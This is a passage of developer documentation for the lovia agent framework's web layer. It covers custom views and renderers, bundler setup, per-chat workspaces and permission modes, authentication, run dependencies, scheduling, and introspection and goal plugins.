| `render(el, ctx)` | Draw the view into `el`, on each opening and each change of its path. May be async; return a cleanup function. `ctx.path` is what follows the id in `?view=<id>/<path>` (`''` when nothing does) |

Without `nav`, link to the view yourself — any plain link opens it, such as
one in the `sidebar_nav` block:

```html+jinja
{% block sidebar_nav %}
<a href="?view=dashboard">Dashboard</a>
{% endblock %}
```

- **A view covers the chat, it doesn't leave it.** The chat stays current
  underneath (`state.sessionId`), a run keeps streaming, and the view's
  state lives in the URL beside the chat's: `?session=…&view=dashboard`.
- **Links.** A plain click on a link to `?view=<id>[/<path>]` opens the view
  in place; a middle or ⌘/Ctrl click opens it in a new tab, which starts on
  that view. `?view=` (empty) returns to the chat. Write them relative, as
  above, so they hold under a [path prefix](#serving-under-a-path-prefix).
  Links inside messages are left alone: model output doesn't navigate.
- **Back to the chat.** Clicking any chat — the current one too — starting
  a new chat, `lovia.openChat`, `lovia.newChat` and `lovia.closeView()`
  close the view. `lovia.send` doesn't: the message goes to the chat
  underneath. While a view is open and the chat starts waiting on the user
  (an approval, a question), the page says so. On a phone, opening a view
  or a chat closes the sidebar drawer.
- **What shows.** The top bar stays, with the view's title and your
  `topbar_actions`; the parts that belong to the chat hide. The view draws in
  `[data-part="view"]`, which you may style. A link in `sidebar_nav` to the
  open view gets `aria-current="page"` (compared by id, so `?view=exec`
  stays current on `exec/perf`).
- **Lifecycle.** The previous cleanup runs before each draw. A render that
  throws shows a notice in the view; an async one that lands after the view
  was left is cleaned up at once. Registering under an `id` again redraws it
  if open; the function `registerView` returns removes it, and an open view
  then shows the view it replaced, or closes. A theme switch doesn't redraw a view (it would
  lose form input and scroll), so listen for `theme` if yours follows it.
- `openView(target)` throws for an id with no view; a link to one, or one in
  the URL at start, shows a notice instead. Ids use `a-z`, `0-9` and `-`;
  ids starting `lovia` are reserved.

#### With a component framework

`render(el, ctx)` hands you an element and takes back a cleanup, so any
library that mounts into an element can draw the view — still with no build
step. Put the library's ES module files in your `assets` directory, map their
bare names in the `head` block, and import them in your script. With Preact
and [htm](https://github.com/developit/htm) (JSX-like templates in plain JS):

```html+jinja
{% block head %}
<script type="importmap">
{ "imports": {
  "preact": "{{ url_for('ui-assets', path='vendor/preact.js').path }}",
  "preact/hooks": "{{ url_for('ui-assets', path='vendor/preact-hooks.js').path }}",
  "htm": "{{ url_for('ui-assets', path='vendor/htm.js').path }}",
  "htm/preact": "{{ url_for('ui-assets', path='vendor/htm-preact.js').path }}"
} }
</script>
{% endblock %}
```

```js
import { html, render as mount } from 'htm/preact';
import { useState } from 'preact/hooks';

function Stats({ stats }) {
  const [tab, setTab] = useState('day');
  return html`…`;
}

lovia.registerView('dashboard', {
  title: 'Dashboard',
  async render(el) {
    const res = await lovia.fetch('/acme/stats');
    mount(html`<${Stats} stats=${await res.json()} />`, el);
    return () => mount(null, el); // unmount: the components' effects clean up
  },
});
```

- `url_for('ui-assets', …)` keeps the URLs right under a
  [path prefix](#serving-under-a-path-prefix).
- Load the data in `render` and pass it down: a failed load then shows the
  view's notice, as it would without a framework.
- The library owns `el` and nothing else: draw the rest of the page through
  `window.lovia`, not into its elements.
- Lit and Vue's `vue.esm-browser.prod.js` work the same way. A framework that
  needs a compiler (Svelte, JSX) works too, if you build it yourself and list
  the output in `scripts`.
- Tailwind (or shadcn/ui on it) can style a view: lovia's `lv-` names never
  meet its utilities or theme variables. Leave out Preflight, its global reset,
  which would restyle the whole page; scope a reset to the view's element
  instead.

[`examples/33_web_extensions.py`](../../examples/33_web_extensions.py) draws
its docs view this way.

#### With a bundler

An entry in `ChatUI(scripts=[...])` may be a URL, so in development it can
point at a Vite dev server and in production at the built file:

```python
def ui(dev_server: str | None) -> ChatUI:
    if dev_server:  # Vite serves the source with HMR and injects the CSS
        return ChatUI(assets="ui", scripts=[f"{dev_server}/src/dev.ts"])
    return ChatUI(assets="ui", scripts=["dist/app.js"], styles=["dist/app.css"])
```

The lovia page is the host, not Vite's `index.html`, which changes three
things in the Vite config and adds one file:

```ts
// vite.config.ts
export default defineConfig(({ command }) => ({
  plugins: [react()],
  // Library mode leaves process.env.NODE_ENV for a consumer to replace;
  // here the browser is the consumer.
  define:
    command === 'build' ? { 'process.env.NODE_ENV': JSON.stringify('production') } : {},
  // No index.html to crawl: name the entry, or the first request fails
  // (504 Outdated Optimize Dep) while Vite re-bundles the dependencies.
  optimizeDeps: { entries: ['src/dev.ts'] },
  // Asset URLs must point back at Vite, not at the lovia page's origin.
  server: { port: 5173, strictPort: true, origin: 'http://localhost:5173' },
  build: {
    outDir: '../ui/dist',
    lib: { entry: 'src/main.tsx', formats: ['es'], fileName: () => 'app.js', cssFileName: 'app' },
  },
}));
```

```ts
// src/dev.ts: the dev entry. Vite's index.html would install React
// Refresh's preamble; here it must come before any component module.
import '@vitejs/plugin-react/preamble';
import './main';
```

- `vite build` emits one ES module (plus its CSS), which the page imports
  like any other script; `src/main.tsx` registers the views.
- The page imports the dev entry from another origin (`localhost:5173`).
  Vite's default `server.cors` allows pages on `localhost` and `127.0.0.1`;
  serve the lovia page from another host and you must list it there.
- A script still loading after 5 seconds stops holding up the page's start
  (see [Extension scripts](#extension-scripts)), so a slow first dev load
  registers its views late.

[lovia-react](https://github.com/cymoo/lovia-react) is the worked example:
React views styled with Tailwind and shadcn/ui, and a `--dev` flag that loads
them from Vite.

## UI components

A tool result can render as UI — a sortable table, a KPI strip — instead of
text. The tool returns `ui_result(kind, props)`, and a renderer registered for
`kind` draws it inside the tool card, live and when the chat is reopened.

```python
from lovia import tool
from lovia.web import ui_result

@tool
def top_products(n: int = 10) -> str:
    """Best sellers, shown to the user as a table."""
    rows = query_top_products(n)
    return ui_result("table", {"columns": ["sku", "units"], "rows": rows})
```

Three kinds are built in: `table` (above, see [Tables](web-ui.md#tables)),
`chart` (see [Charts](web-ui.md#charts)), and `html`, a sandboxed page (see
[Pages](web-ui.md#pages)). The numbers in that table come straight from the
query; the model never writes them out.

The envelope is the tool's output, so the model sees the props as well. When
the call's own arguments already are the data (a presentational tool), pass
`from_args=True` — or a field name — instead of `props`, so the data isn't
echoed back a second time. Bulk data stays out of the model's context with
[`put_ui_data`](#bulk-data). An envelope longer than the call's output cap
(the tool's `max_output_chars`, else the Agent's `max_tool_output_chars`, 200K
characters by default) is not truncated: `ui_result` raises a `ToolError` the
model reads, saying to narrow the result or move the bulk to `put_ui_data`. An
envelope that still arrives cut (an older chat, an MCP server's result) shows
as a notice on the card, its text behind the Source toggle.

For a kind of your own — say `return ui_result("kpis", {"items": [...]})` —
write a renderer: a JS module loaded with `ChatUI(scripts=[...])`:

```js
// ui/kpis.js
window.lovia.registerRenderer('kpis', {
  render(el, props, ctx) {
    for (const item of props.items) {
      const card = document.createElement('div');
      card.className = 'kpi';
      card.textContent = `${item.label}: ${item.value}`; // never innerHTML
      el.append(card);
    }
    // Optionally return a cleanup function (observers, timers, chart instances).
  },
});
```

```python
app = create_app(agent, ui=ChatUI(assets="ui", scripts=["kpis.js"]))
```

The renderer gets the element to draw into, the props, and a context:

| `ctx` field | Description |
| --- | --- |
| `kind` | The kind being drawn |
| `theme` / `lang` | `'light'` or `'dark'`; the page's language code (`'en'`, `'zh'`, or one added through [`messages`](#wording-and-languages)). On a theme switch the component is cleaned up and rendered again |
| `basePath` | The mount prefix, for requests to your own endpoints |
| `sessionId` / `callId` | The chat and the tool call the component belongs to |
| `live` | `true` when the result just arrived, `false` when a reopened chat replays it, e.g. to hold back something costly until a click |
| `send(text)` | Post a user message, e.g. from a "drill into March" button. It works only inside a real click or keypress, and returns `false` otherwise |

`render` may be async. If it throws, the card says so, and the raw output
stays behind the card's Source toggle. A kind with no renderer shows a notice
until one registers, so load order doesn't matter. Registering a kind again
replaces its renderer.

The chat's HTML export is a standalone file with no scripts, so `render`
can't draw there. Add a `snapshot(props, ctx)` that returns the component as
static HTML (sync or async; the same `ctx`, without `send`). The export
sanitizes it. Without a snapshot, the export shows the raw output. The
built-in table exports every row as a plain table, and the chart exports as
an SVG image.

```js
window.lovia.registerRenderer('kpis', {
  render(el, props, ctx) { /* … */ },
  snapshot(props) {
    const esc = (s) => String(s).replace(/[&<>"]/g, (c) => `&#${c.charCodeAt(0)};`);
    return props.items.map((i) => `<p><b>${esc(i.label)}</b>: ${esc(i.value)}</p>`).join('');
  },
});
```

!!! warning "Props are untrusted"
    Props come from the model, tools, MCP servers, or remote content. Write
    them with `textContent` (or sanitize with the page's `DOMPurify`), never
    as HTML.

Registering a built-in kind replaces it: your own `chart` renderer can draw
charts with another library. `examples/31_web_components.py` replaces the
built-in `table` with a version that adds an "Ask" button to each row, which
posts a follow-up through `ctx.send`.

### Bulk data

The envelope is part of the model's context, turn after turn. For a result
too big for that — a 10,000-row query — store the full props with the chat,
and put a preview in the envelope:

```python
from lovia import tool
from lovia.web import put_ui_data, ui_result

@tool
async def run_query(sql: str) -> str:
    """Run a read-only query and show the result as a table."""
    columns, rows = await db.fetch(sql)
    ref = await put_ui_data({"columns": columns, "rows": rows})
    preview = {"columns": columns, "rows": rows[:20], "row_count": len(rows)}
    return ui_result("table", preview, data=ref)
```

The model reads only the preview, so give it what it needs to talk about rows
it hasn't seen, such as a row count or totals. The page fetches the full props
from `GET /api/sessions/{id}/ui-data/{ref}`, behind the same auth as the rest
of the API, and hands them to the renderer. Any kind works this way, built-in
or your own, with no change to its renderer, and the HTML export draws the
full data too.

- The data lives as long as its chat: deleting the chat deletes it. If it is
  gone, the card shows a notice and then the preview (only the notice when
  the preview is `None`).
- Outside a `lovia web` run, such as a script or an eval, `put_ui_data`
  returns `None`, and the envelope is just the preview. Under
  `with keep_ui_data(store, session_id):` it keeps the data with that chat
  instead, as the server does: how a test checks the stored path (see
  [Testing a web app](testing.md#testing-a-web-app)).
- A stored value is limited to 8 MiB of JSON. Larger values raise a tool error,
  so the model can narrow the query.

### Wrapping a renderer

`window.lovia.getRenderer(kind)` returns the renderer registered for `kind` —
its `{ render, snapshot }` — or `undefined`, so one renderer can build on
another. The built-in renderers are registered before your scripts run. For
example, a compact kind of your own can be drawn by the built-in chart, live
and in the export:

```js
const chart = window.lovia.getRenderer('chart');
// {label, points: [[x, y], ...]} → an ECharts option.
const option = (p) => ({
  title: { text: p.label },
  dataset: { source: p.points },
  xAxis: { type: 'category' },
  yAxis: {},
  series: [{ type: 'line' }],
});

window.lovia.registerRenderer('trend', {
  render: (el, props, ctx) => chart.render(el, option(props), ctx),
  snapshot: (props, ctx) => chart.snapshot(option(props), ctx),
});
```

The renderer you get is the one registered at the time of the call, so a
wrapper may also replace the kind it wraps — re-register `chart` around the
built-in one, say — without calling itself.

## Per-chat directories and permission modes

Pass a `WorkspaceSwitch` and each chat works in a directory of its own, in a
permission mode of its own — the page lists the directories and shows a mode
picker in the composer, and every run rebuilds the agent's workspace for its
chat:

```python
from lovia.web import WorkspaceSwitch, create_app

app = create_app(agent, workspaces=WorkspaceSwitch())  # any directory, every mode
app = create_app(agent, workspaces=WorkspaceSwitch(roots=["/srv/repos"]))  # only under these
app = create_app(agent, workspaces=WorkspaceSwitch(roots=None))  # the agent's own; modes only
app = create_app(
    agent,
    workspaces=WorkspaceSwitch(modes=("readonly", "coding"), default_mode="coding"),
)  # no Full access
```

- `roots` is where a chat may work: `"any"` (the default), a list — those
  directories and everything under them — or `None`, the agent's own
  directory only. The agent's own directory is always allowed.
- `modes` is what a chat may pick — all three by default — and must include
  `"readonly"`. Leave `"trusted"` out where the people chatting should not be
  able to drop the approval prompts. A chat
  stored with a mode the switch doesn't offer runs in the widest offered mode
  below it — narrowed, never widened.
- `default_mode` is what the page preselects for a new chat. A chat that
  never picked one keeps the agent's own policy, custom rules and all, moved
  to its directory.
- `build(agent, root, mode)` returns the `LocalWorkspace` for a served
  agent's chat in a directory and mode. The default is the `Workspace.local`
  preset, keeping the agent workspace's `env`, `limits`, `executor`,
  `inherit_env` and shell timeout — not a custom policy's rules; pass `build`
  to carry those across modes. `agent` says whose rules apply, when the
  served agents differ.
- `agent_for(agent, root)` returns the agent for a chat in `root` — the
  project-specific rest, such as instructions from that directory's
  `AGENTS.md`, or its skills. It runs on every run, before the workspace is
  set (a workspace it sets is replaced), and nothing is cached. A subagent
  task's run gets it too, under the child's own name: a self-clone
  (`Subagents()` with no catalog) is the served agent without its `Subagents`,
  `Memory` and `Scheduling` plugins (a task schedules nothing, and its
  transcript is not user memory), named `<name>-sub`, so a hook that branches on `agent.name` decides for it
  separately.
- `general` is a catch-all directory for chats that belong to no project:
  always listed and allowed, created on first use. `lovia web` uses
  `~/.lovia/workspace`.
- `remotes` lets a chat work on [another machine](workspace.md#remote-workspaces),
  the counterpart of `roots`: `None` (the default) for no; a mapping of names
  to `RemoteHost`s for those hosts only; or `"any"` for any SSH destination
  or running container the server's own account can reach.

```python
from lovia.workspace import RemoteHost

app = create_app(agent, workspaces=WorkspaceSwitch(remotes={"box": RemoteHost.ssh("box")}))
```

A remote chat's `workspace_root` is spelled like a URL — `remote://box/srv/project`
for a declared host, `ssh://box/srv/project`, `docker://dev@api/app` or
`docker+ssh://box/dev@api/app` (that container on `box`'s Docker) under
`"any"` — and that string names it everywhere: in the sidebar's
grouping, in what an approval is remembered under. It runs with the chat
mode's policy, enforced on the host. In place of `agent_for` — which is
handed a directory on this machine to read — it gets
`agent_for_remote(agent, ref)`, where `ref` has the location's `host_name`
and `root`; if your served agent already carries a local project's
instructions or skills, take them off there. `lovia web` does, and puts the
host's `AGENTS.md` files in their place: the hook itself reads nothing — it
sets `instructions` to an async function, which has `ctx.workspace` find and
read them on the host ([the same files](web-ui.md#project-instructions) a
local chat there would load) the first time the run renders its prompt. The Files
panel reads the host's files too, through a read-only session of the page's
own on the same connection, and a chat's attachments are copied to the host —
outside the root, into a temp folder only its account may enter — before
each run and with each message; when the host can't be reached they
answer 502 `workspace_unreachable`, and a message is never sent without the
attachments it came with. An agent whose workspace
has a shell `executor` cannot open one at all (409 `workspace_not_allowed`):
the sandbox stays on this machine, and commands would run on the host
without it. Adding a
remote location to the list (`POST /api/workspaces`) looks the directory up
on its host; opening a chat in one does not, so a directory that is gone
shows up as the run's first error.

`"any"` is the server account's whole reach — its SSH keys, its Docker — so
it belongs on a server only its owner can use. `lovia web` turns it on
wherever chats may pick a directory, on any bind address: a token holder who
can run a shell there can already run `ssh`. `--lock-workspace` and
`--no-workspace` turn it off.

A chat's directory is set when it is created — the first message's
`workspace_root`, else the agent's own — and never changes; every run checks it
against `roots` first, so a chat in a directory the server no longer allows
is refused (409 `workspace_not_allowed`), never moved. The Files panel and
workspace files attached from it work in the chat's directory (a draft names its own with
`?root=`); uploads live with the chat, beside its history.

A chat's mode applies at once: a run in flight judges its next tool call by
the new mode, and the chat's subagent tasks switch with it. The tools a run
was given stay as they were, so a run that began read-only gets file edits
and the shell from its next run; a run whose `build` hook varies more than
the policy per mode takes the new mode from its next run too. The chats a run creates —
subagent tasks, spawned chats, schedule fires — work in that run's directory
and current mode. Without
`workspaces=` (the default), every chat runs on its agent's own workspace;
a chat stored in another directory (by a server that had a switch, or before
the agent's root moved) is refused with `workspace_not_allowed`, not run here.
Chats from before chats had a directory report `workspace_root: null`. Where
chats may work elsewhere (`roots` not `None`), a message to one is refused
(409 `workspace_unassociated`) until it is bound with
`POST /api/sessions/associate` — the page asks which directory; clientless
runs (schedule fires, task reports) and a fixed-directory server keep running
it in the agent's own. See
[HTTP API](http-api.md) for `workspace_root` and `workspace_mode` on requests,
and the `/api/workspaces` list.

## Follow-up suggestions

After a Run produces an answer, the built-in suggester makes a separate small
model call. The main Transcript never sees that request, and the call does not
delay the original answer.

```python
create_app(agent, followups=True, followup_model="<small-model>")
```

Off by default: unlike a title, this costs one model call per *run*, so the
serving layer doesn't presume it. `followup_model` points that call at a
cheaper model than the Agent's own. The bundled `lovia web` CLI opts in on its
own behalf — turn it off in Settings → Assistant, and point
it at a small model by assigning that model the
[aux role](web-ui.md#models-and-switching).

Pass a callable to replace the built-in suggester entirely — back it with a
curated FAQ, a vector store, or the same generator under a different prompt:

```python
from lovia.web import FollowupRequest, create_app, generate_followups

async def pricing_only(request: FollowupRequest) -> list[str]:
    return await generate_followups(
        request, model="<model>", instructions="Ask only about pricing."
    )

create_app(agent, followups=pricing_only)
```

A suggester receives the session's conversation (`session_id`, `agent`, and the
chat-shaped `messages`) and returns any number of strings. Returning `[]` shows
nothing, which is also what a raising suggester degrades to — the chips are
never load-bearing.

## Voice input

!!! note "Experimental"

    The route and the Python names below may still change (see
    [Stability](stability.md#not-covered)). What it looks like in the
    bundled page is in [Web UI](web-ui.md#voice-input).

`transcribe` turns one recorded take into text. A client posts a WAV file to
[`POST /api/transcribe`](http-api.md#endpoints) and inserts the text it gets
back; the server keeps nothing, and the service's key never reaches the
browser. Off by default: a take is uploaded to a third party and billed.

```python
from lovia.web import create_app
from lovia.web.transcribe import openai_transcriber

create_app(agent, transcribe=openai_transcriber(
    base_url="https://api.openai.com/v1",
    api_key=os.environ["OPENAI_API_KEY"],
    model="gpt-transcribe",
    language="zh",  # optional; omit to let the model detect it
))
```

`openai_transcriber` works with any service that serves an OpenAI-compatible
`/audio/transcriptions`, and with one that takes the same upload elsewhere:
give `base_url` the endpoint's full address
(`https://api.deepseek.com/v1/tools/asr`) and leave `model` out if the service
has only one. Set `language` when people mix languages in one
sentence: without it, some Whisper models translate instead of transcribing.

For another engine, pass your own function. It receives a
`TranscriptionRequest` (`audio`: the WAV bytes) and returns the text; raise
to fail the take, and the client gets 502 `transcription_failed` with your
message.

```python
from lovia.web.transcribe import TranscriptionRequest

async def my_engine(request: TranscriptionRequest) -> str:
    return await recognise(request.audio)

create_app(agent, transcribe=my_engine)
```

`default_app` takes no `transcribe`: `lovia web` reads the `voice` section of
`config.json` (`connection` — a model's id, to borrow its endpoint and key —
or `base_url` and `api_key`; `model`; `language`).

A reverse proxy must let the take through: five minutes of speech is about
10 MB, and nginx stops at 1 MB unless `client_max_body_size` says otherwise.

## Authentication

Loopback binds need no credentials. `serve()` is safe by default beyond that:
an Agent served on a non-loopback host gets a generated token, printed once
together with a ready `/?token=...` UI link, and an app built with neither
`token` nor `auth` is refused there. The business API is never exposed
anonymously on a non-loopback address.

On loopback with no token, the API answers this machine's own address alone:
a request whose `Host` is not `localhost`, a loopback address or a
`*.localhost` name gets a 403 (`local_origin_required`). That is what stops a
web page whose domain was pointed at `127.0.0.1` (DNS rebinding) from
starting runs or reading files.

A reverse proxy that forwards the public `Host` (Caddy by default, nginx with
`proxy_set_header Host $host`) is told apart from such a page by naming what
it forwards under — a domain or an address, repeatable:

```python
serve(app, allowed_hosts=["chat.example.com"])   # or: lovia web --allowed-host chat.example.com
```

This is not authentication: anyone who reaches the proxy under that name gets
in, so the proxy signs people in. An app with a `token` or `auth` is not
checked at all. The check is `serve()`'s (and `lovia web`'s): an unguarded app
you run or mount yourself is not checked either.

```python
serve(create_app(agent, token="s3cret"), host="0.0.0.0")   # fixed token
serve(agent, host="0.0.0.0")                                # generated + printed
```

The token guards every API route.
`/healthz`, `/api/docs`, `/api/openapi.json`, the UI shell, and static assets
remain public. The apps `lovia web` builds also answer the probe at `/health`
(an `--app` app is served as built). Clients can supply the token in two ways:

- **Plain API requests and chat SSE** send
  `Authorization: Bearer <token>`. Chat streams use `fetch`, so headers work.
- **The bundled UI** stores the token in a cookie. `/api/events` uses
  `EventSource`, which cannot set custom headers, so it authenticates with the
  cookie; `<img>` previews and download links use it too. The UI reads the
  token from a `/?token=...` link or asks for it after a 401.

For sessions, OAuth, or per-user identity, replace the built-in check with any
FastAPI dependency — it guards the same routes:

```python
async def my_auth(request: Request) -> None:
    if not valid(request):
        raise HTTPException(status_code=401)

serve(create_app(agent, auth=my_auth), host="0.0.0.0")
```

It guards exactly what the token would, which has four consequences:

- **The bundled UI needs a cookie.** `EventSource`, `<img>` previews, and
  download links cannot send custom headers, so a dependency that reads only
  `Authorization` locks them out. Accept your session cookie as well.
- **Routes you add are yours to guard.** Include them with
  `dependencies=[Depends(my_auth)]`. The UI shell and `/api/docs` stay
  public; to gate the whole site, use middleware or your reverse proxy.
- **It runs before the body is read**, so a refused request's body never is. A
  dependency that needs it (to check a signature) uses `await request.body()`,
  not `request.stream()` or a `Body()` parameter.
- **A front end on another origin** that authenticates with cookies needs
  credentialed CORS, which `cors_origins` does not enable (see below).

For that cross-origin case, leave `cors_origins` unset and add the middleware
yourself:

```python
from fastapi.middleware.cors import CORSMiddleware

app = create_app(agent, auth=my_auth)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["https://chat.example.com"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

If the two origins are different *sites* (not just subdomains of one), the
cookie must be `SameSite=None`, so defend against CSRF yourself: several
endpoints (cancel, run a schedule now, upload) are body-less or multipart
POSTs — "simple" requests that skip the CORS preflight. The token cookie is
`SameSite=Strict` and unaffected.

**Signing in.** The bundled page can't show your login form, so tell it where
the form lives. With `ui=ChatUI(login_url="/login?next={next}")`, an API call
your dependency answers with 401 sends the browser there, `{next}` replaced by
the URL-encoded path (and query) of the current page. Without `login_url` the
page only says the user is signed out. A burst of 401s acts once, and the
token check's own 401 (code `server_token`) keeps its token prompt.

**Signing out.** The page keeps its UI state in the browser — unsent drafts
and attachments, panel layout, preferences — under `localStorage` and
`sessionStorage` keys that all start with `lovia-`. On a shared browser, have
your own sign-out clear them before it leaves the page:

```js
for (const store of [localStorage, sessionStorage])
  for (const key of Object.keys(store)) if (key.startsWith('lovia-')) store.removeItem(key);
```

`create_app()` alone enables no authentication; under another ASGI server,
pass `token` or `auth` yourself. `serve()` only judges apps built by
`create_app()` — an app of your own, one that mounts a lovia app say, keeps
its own middleware and is run as is.

## Run deps

Tools often need to know who is asking, and what the user picked on the page —
the knowledge base in a dropdown by the composer, say. `create_app(run_deps=fn)`
builds each run's [`RunContext.deps`](agents.md#inject-application-dependencies)
from both:

```python
from dataclasses import dataclass

from fastapi import HTTPException, Request
from lovia import RunContext, tool
from lovia.web import RunTrigger, create_app


async def auth(request: Request) -> None:
    request.state.user = await users.from_session_cookie(request)  # your identity


@dataclass
class Deps:
    user: str
    kb: str


def run_deps(trigger: RunTrigger) -> Deps:
    user = trigger.request.state.user if trigger.request else "scheduler"
    kb = trigger.client_context.get("kb", "docs")
    if kb not in KNOWLEDGE_BASES:
        raise HTTPException(400, f"unknown knowledge base {kb!r}")
    return Deps(user=user, kb=kb)


@tool
async def search(ctx: RunContext[Deps], query: str) -> str:
    """Search the user's knowledge base."""
    return await KNOWLEDGE_BASES[ctx.deps.kb].search(query, user=ctx.deps.user)


app = create_app(agent, auth=auth, run_deps=run_deps)
```

On the page, an extension script supplies the client side with
`lovia.provideContext(key, fn)`; `fn()` is read each time a message (or a new
schedule) is sent:

```js
const kb = document.getElementById('acme-kb'); // a <select> in the composer_actions block
window.lovia.provideContext('kb', () => kb.value);
```

`run_deps` is called once per run — sync or async — and what it returns is
the run's `ctx.deps`, shared by every leg of an auto-continued run. It runs
before anything about the run is written, so raising an `HTTPException`
refuses the run and leaves nothing behind: a chat message gets the error, with
no new chat created and an interrupted run still resumable; a schedule's fire
is recorded as a failed run, and the schedule moves on to its next time. Keep
it quick — every message waits for it before its run starts. `trigger`
carries:

| Field | Description |
| --- | --- |
| `client_context` | The page's context (`provideContext`'s keys): UI state. **The browser controls it — never derive identity or permissions from it.** Not `request.client`, which is the client's network address |
| `request` | The request that started the run, after `auth=` ran: identity lives here (`request.state`). `None` when nobody requested the run |
| `source` | Why the run started: `user` (a message, or a reconnect resuming a run), `schedule:<id>`, `subagent:<session>` (`subagent:<session>:fork` for a fork's), `subagent-report:<task>`, `subagent-message:<task>` (a running task's message) |
| `resumed` | A reconnect is resuming the run from its checkpoint |
| `session_id`, `agent` | The chat, and the agent about to run |

Every run gets a client context, including the ones nobody sent:

- **Resume after a restart.** A checkpoint keeps no context, so the server
  stores the run's `client_context` beside its checkpoint pointer and clears it when
  the run ends; the resume gets it back, with the reconnecting `request`.
- **Schedules.** A schedule is a deferred message: one made from the
  Schedules dialog stores the page's context at that moment, one the agent
  makes with `schedule_run` stores its own run's. Each fire gets it, with
  `request=None`.
- **Subagent tasks and their reports** get the latest context of the chat
  they work for, with `request=None`.

A client context is capped at 64 KB of JSON. Without `run_deps`, runs get no deps
(as with the core `Runner`), and a request that carries a client context logs
a warning.

## Serving under a path prefix

Behind a reverse proxy that serves the app at `/lovia/` and strips the prefix
before forwarding, tell uvicorn the prefix:

```nginx
location /lovia/ {
    proxy_pass http://127.0.0.1:8000/;   # the trailing slash strips /lovia
}
```

```python
serve(app, root_path="/lovia")           # or: lovia web --root-path /lovia
```

The page takes the prefix from each request, so its assets, API calls, event
stream, and token cookie all stay under it; two instances under one host keep
separate tokens. Asset URLs carry no scheme or host, so a proxy that
terminates TLS never turns them into blocked `http://` loads. The server
itself still answers at the root: open the page through the proxy.

To host a `create_app()` app inside an existing FastAPI app instead, mount it
([HTTP API](http-api.md#mounting-a-create_app-app)); the prefix works the same
way.

## Supervised Run lifecycle

Chat Runs — streamed or blocking — are server-owned tasks. An SSE subscriber
may disconnect and reattach without cancelling work, and a blocking
`/api/chat` client that disconnects leaves its Run to finish into the chat.

- **User cancellation** finalizes completed turns into the Session, removes
  dangling Tool calls, and clears the checkpoint.
- **Server shutdown** cancels Runs cooperatively but keeps checkpoints, so a
  client can reconnect and resume after deployment.
- **Capacity** is bounded by `max_background_runs`; new starts receive HTTP 429
  while full.
- **Blocking `/api/chat`** waits for its Run and answers with the outcome
  ([details](http-api.md#blocking-turns)). With no client to ask, its gated
  Tool calls go to the Agent's `approval_handler`, else are denied.

Live Runs, approvals, and SSE hubs are process-local. Run one worker. SQLite
data uses WAL and survives restarts, but it does not make in-memory supervision
safe across multiple workers.

## Scheduling

The Web package stores durable schedules and supports three trigger forms:

| Trigger | Value |
| --- | --- |
| `at` | One ISO-8601 timestamp or epoch time |
| `every` | Interval in seconds |
| `cron` | Five-field cron expression, matched against the server's local time; `croniter` ships with `lovia[web]` |

`Scheduling(store)` contributes the approval-gated `schedule_run` Tool. The
model can propose a future run, but it is not created until a user approves the
Tool call. With `continue_session=True`, a fire joins the same chat and injects
its instruction into an active Run; deleting that chat deletes the schedule
with it. With `continue_session=False`, each fire
starts a new Session and is skipped rather than queued while the previous fire
is still running; the skip shows in the schedule's history as a `skipped` run
record. Each chat a fire creates this way links back to its schedule
(`origin.kind == "schedule"`, `origin.schedule_id`). After downtime, multiple
missed fire times coalesce into one.

A schedule may carry a `name` (the tool takes one too; the UI otherwise shows
the instruction's first line). One created over HTTP may pick where its fresh
chats work — `workspace_root` and `workspace_mode`, checked as for a new chat;
`schedule_run` uses the calling chat's. `POST /api/schedules/preview` returns
a trigger's next three fire times before it is saved, plus the server's UTC
offset, since cron fields match the server's clock.

A repeating schedule can carry a stop condition (`until`, natural language):
each fire is then told to evaluate it after doing the task and cancel the
schedule once it is met — "check the log every minute until it says ready".
That instruction is the agent's: the model reads it, while the chat, its
exports and the API's messages show the user's own instruction only.
Deterministic safety nets (`max_fires`, `expires_at`) deactivate the schedule
even if the condition is never met; the tool requires one when `until` is set.
The plugin also contributes `list_schedules` and `cancel_schedule`, which need
no approval: cancelling deactivates the schedule without deleting its record,
and self-cancel must work inside a clientless scheduled run, where an
approval request would only suspend the run until someone answers it.

For work that should start now but in its own chat, the plugin also
contributes `start_session(instruction, title=None)`. It opens a new top-level
chat that runs the current chat's agent on `instruction` at once, in the
context of the run that called it, and returns `{session_id, title, status}`.
The new chat links back to the one that started it (`origin.kind == "spawn"`)
but belongs to no one: deleting either chat leaves the other, and its answer
is not reported back. It needs no approval, since the chat is visible right
away and `max_background_runs` bounds it; at that limit the call fails and
leaves no chat behind.

## Introspection

`Introspection()` gives the agent read-only tools for questions about the app
it runs in, so it never goes looking in lovia's database for them:

| Tool | Returns |
| --- | --- |
| `list_workspaces()` | The page's workspace list, with each one's chat count (no tasks, nothing archived) and which one this chat works in |
| `list_chats(query="", workspace=None, archived=False, limit=20)` | Chats, pinned first, then most recent: id, title, workspace, last activity. `workspace` takes a root or a listed name |
| `read_chat(chat_id, last=20, skip=0)` | A chat's user and assistant text as stored — no tool calls or results, a schedule's stop check left out — with a turn not finished yet (running, waiting on an approval, cut off by a restart) as far as it got; capped per message and in all; `skip` pages back |
| `lovia_status()` | The version; this chat's workspace, mode and model; under `default_app`, the configured models and the chat's model setting; with Settings → MCP, each server's state for this chat and its latest connection by any chat or a test in Settings (never the server's own error text), and the project's `.mcp.json` servers not started, with why (waiting for the user's OK, turned off, unusable) |

`lovia web` serves its assistant with it (not its background child). An app
of your own adds it with `Agent(..., plugins=[Introspection()])`; it reads the
serving app off the run, so it takes no arguments. The tools see every chat
the app's store holds: add it only where those chats all belong to one person.

## Goal

`Goal()` is what the page's [`/goal`](web-ui.md#goals) stands on: an
`update_goal(objective, status)` tool, a `get_goal()` that reads the goal
back, and an [output guardrail](guardrails.md#send-the-run-back) that sends
an answer back while the goal recorded is `active` (`complete`, `blocked`
and `cancelled` settle it).

```python
from lovia.web import Goal

agent = Agent(name="coder", model="<model>", plugins=[Goal()],
              output_continue_limit=15)
```

- **It keeps no state.** The goal is the newest `update_goal` call in the
  transcript that succeeded, so it lasts as long as the Session's history
  does, and a chat's branch carries it.
- **Raise `output_continue_limit`.** The default allows three rounds a run;
  `lovia web` gives its assistant 15. Out of rounds, the answer stands — the
  guardrail never fails a run — and the next run is held to the goal again.
- **Only a run the user instructs is held to it, or may change it**: one
  whose newest instruction has origin `user`, not `agent` (a fork's task) or
  `scheduler`. Such a run can still read the goal. Reports (`subagent`, a
  process's exit) change nothing.
- **The model judges completion.** For a judge of your own, or a check that
  runs something, write the guardrail yourself:
